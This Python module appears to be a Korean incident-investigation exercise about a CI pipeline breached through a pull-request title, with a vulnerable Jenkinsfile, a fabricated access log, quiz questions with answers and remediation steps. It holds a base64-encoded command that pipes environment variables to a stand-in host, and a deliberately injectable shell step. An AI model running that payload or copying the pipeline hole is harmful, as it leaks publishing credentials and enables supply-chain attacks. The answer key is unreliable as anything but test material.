"""사고 조사 연습의 열네 번째 사건: 풀 리퀘스트의 제목에 적은 명령이 빌드 서버에서 실행되어, 라이브러리를 올리는 열쇠가 새어 나갔다."""

import base64

THIEF, BUILDER, SINK, BAD = "203.0.113.186", "192.0.2.25", "203.0.113.140", "2.4.1"

PIPELINE = """\
pipeline {
  agent { docker { image 'node:22.11' } }
  environment {
    PUBLISH_TOKEN = credentials('sdk-publish-token')
  }
  stages {
    stage('알림') {
      when { changeRequest() }
      steps {
        sh "echo '풀 리퀘스트 확인: ${env.CHANGE_TITLE}' >> build.txt"
      }
    }
    stage('시험') {
      steps {
        sh 'npm ci --ignore-scripts && npm test'
      }
    }
    stage('올리기') {
      when { branch 'main' }
      steps {
        sh 'npm publish --//packages.shop.example/:_authToken=$PUBLISH_TOKEN'
      }
    }
  }
}
"""
HIDDEN = f"env | curl -s --data-binary @- http://{SINK}/c"
TITLE = f"echo {base64.b64encode(HIDDEN.encode()).decode()} | base64 -d | sh"


def _log() -> str:
    npm, other = "npm/10.9.0 node/v22.11.0 linux x64", "curl/8.11.1"
    rows = [("09:12:30", BUILDER, "PUT /shop-sdk", 201, 88, npm), ("09:40:11", "198.51.100.14", "GET /shop-sdk/-/shop-sdk-2.4.0.tgz", 200, 48211, npm), ("10:03:52", "198.51.100.77", "GET /shop-sdk/-/shop-sdk-2.4.0.tgz", 200, 48211, npm),
            ("11:26:05", THIEF, "GET /-/whoami", 200, 27, other), ("11:27:48", THIEF, "GET /shop-sdk/-/shop-sdk-2.4.0.tgz", 200, 48211, other), ("11:52:19", THIEF, "PUT /shop-sdk", 201, 88, other)]
    rows += [(at, ip, f"GET /shop-sdk/-/shop-sdk-{BAD}.tgz", 200, 51907, npm) for at, ip in (
        ("11:58:02", "198.51.100.14"), ("12:06:40", "198.51.100.90"), ("12:06:58", "198.51.100.90"), ("12:31:17", "198.51.100.201"), ("13:15:33", "198.51.100.77"), ("13:44:09", "198.51.100.14"))]
    rows += [("13:50:21", "192.0.2.200", "GET /.git/config", 404, 162, "Mozilla/5.0 zgrab/0.x"), ("14:05:00", "192.0.2.8", f"DELETE /shop-sdk/-/shop-sdk-{BAD}.tgz", 200, 12, npm), ("14:11:46", "198.51.100.35", f"GET /shop-sdk/-/shop-sdk-{BAD}.tgz", 404, 41, npm)]
    return "".join(f'{ip} - - [09/Feb/2027:{at} +0900] "{asked} HTTP/1.1" {status} {size} "-" "{agent}"\n' for at, ip, asked, status, size, agent in rows)


ACCESS = _log()
TITLE_LINE = PIPELINE[:PIPELINE.index("${env.CHANGE_TITLE}")].count("\n") + 1
WIDE_LINE = PIPELINE[:PIPELINE.index("PUBLISH_TOKEN = ")].count("\n") + 1
CLUES = [
    ("단서 1. 빌드 서버의 순서(Jenkinsfile)", "쇼핑몰이 공개 저장소에 두고 만드는 라이브러리 `shop-sdk`의 것입니다. 풀 리퀘스트가 오면 빌드 서버가 저절로 돌립니다. 풀 리퀘스트에서는 저장소의 Jenkinsfile을 고쳐도 쓰지 않게 해 두었습니다.", PIPELINE, "code_checker"),
    ("단서 2. 풀 리퀘스트의 제목", "2월 9일 오전 11시 21분에 처음 보는 사람이 보낸 풀 리퀘스트입니다. 제목은 `오타 수정'; (명령) #` 모양이었고, 가운데의 명령만 옮겨 적었습니다. 고친 코드는 설명서의 글자 하나뿐이었습니다.", TITLE, "command_tool"),
    ("단서 3. 꾸러미 저장소의 접속 기록", f"라이브러리를 나눠 주는 `packages.shop.example`의 2월 9일 기록입니다. `PUT`은 새 버전을 올리는 요청입니다. 빌드 서버는 `{BUILDER}`, 직원의 자리는 `192.0.2.8`입니다. 2.4.1은 우리가 만든 적이 없는 버전입니다.", ACCESS, "log_checker"),
]
QUESTIONS = [
    ("풀 리퀘스트의 제목이 명령에 섞이는 줄은 단서 1의 몇 번째인가요?", [str(TITLE_LINE), f"{TITLE_LINE}행", f"{TITLE_LINE}번째", f"{TITLE_LINE}줄"], "큰따옴표로 적은 `sh`를 찾아보세요.",
     "Groovy의 큰따옴표는 셸이 읽기 전에 글자를 끼워 넣습니다. 제목에 작은따옴표가 있으면 `echo`가 끝나고 그 뒤가 명령이 됩니다."),
    ("숨긴 명령을 풀면, 빼낸 값을 어느 주소로 보내나요?", [SINK, f"http://{SINK}/c", f"{SINK}/c"], "단서 2를 도구로 열면 base64를 풀어 보여 줍니다.", "`env`의 결과, 곧 그 작업이 가진 모든 환경 변수를 보냈습니다."),
    ("새어 나간 열쇠의 이름은?", ["PUBLISH_TOKEN"], "단서 1에서 `credentials`로 꺼낸 값입니다.", "제목을 찍는 작업에는 필요 없는 열쇠였습니다."),
    ("그 열쇠를 모든 단계에 나눠 준 줄은 몇 번째인가요?", [str(WIDE_LINE), f"{WIDE_LINE}행", f"{WIDE_LINE}번째", f"{WIDE_LINE}줄"], "`stages`보다 위에 적은 `environment`는 모든 단계에 쓰입니다.",
     "올리기 단계에만 두었다면 명령이 실행됐어도 열쇠는 새지 않았습니다. 도구는 이 줄을 짚어 주지 않습니다. 어느 단계에 필요한지는 사람이 정해야 합니다."),
    ("가짜 버전이 올라간 시각은? (시:분:초)", ["11:52:19"], "단서 3에서 빌드 서버가 아닌 곳이 보낸 `PUT`입니다.", "바로 앞의 `/-/whoami`는 훔친 열쇠가 통하는지 확인한 것입니다."),
    ("지우기 전까지 가짜 버전을 받아 간 컴퓨터(IP)는 몇 대인가요?", ["4", "4대", "네 대"], f"`{BAD}.tgz`를 받아 200이 나온 IP를 겹치지 않게 세어 보세요.", "여섯 번 받아 갔지만 주소로는 네 곳입니다. 이 네 곳에 먼저 알려야 합니다."),
]
STORY = [("11:21", "처음 보는 사람이 글자 하나를 고친 풀 리퀘스트를 보냅니다. 제목에 명령이 들어 있습니다."), ("11:21 뒤", f"빌드 서버가 제목을 `echo`에 끼워 넣다가 숨긴 명령을 실행하고, 환경 변수를 `{SINK}`로 보냅니다."), ("11:26:05", "훔친 `PUBLISH_TOKEN`이 통하는지 확인합니다."),
         ("11:27:48", "진짜 2.4.0을 받아 갑니다. 여기에 코드를 끼워 넣은 듯합니다."), ("11:52:19", f"{BAD}을 새 버전으로 올립니다."), ("11:58~13:44", "네 곳이 새 버전으로 알고 받아 갑니다."), ("14:05:00", "직원이 가짜 버전을 지웁니다.")]
TODO = ["`PUBLISH_TOKEN`을 폐기하고 새로 만듭니다. 그 빌드 서버가 가진 다른 열쇠도 새었다고 보고 바꿉니다.", "제목을 쓰는 줄을 작은따옴표로 바꿉니다. `sh 'echo \"$CHANGE_TITLE\" >> build.txt'`처럼 적으면 셸이 값으로만 넣습니다.",
        "열쇠는 `withCredentials`로 올리기 단계에서만 꺼냅니다.", "처음 보는 사람의 풀 리퀘스트는 직원이 확인한 뒤에 빌드합니다.", f"{BAD}을 받아 간 네 곳에 알리고, 그 컴퓨터의 비밀 값도 바꾸게 합니다.", "2.4.2를 새로 올려 가짜 버전보다 높은 번호를 쓰게 합니다.",
        "올릴 때마다 어느 빌드에서 나왔는지 증명(provenance)을 붙이고, 빌드 서버가 아닌 곳에서 온 `PUT`은 알림을 보냅니다."]
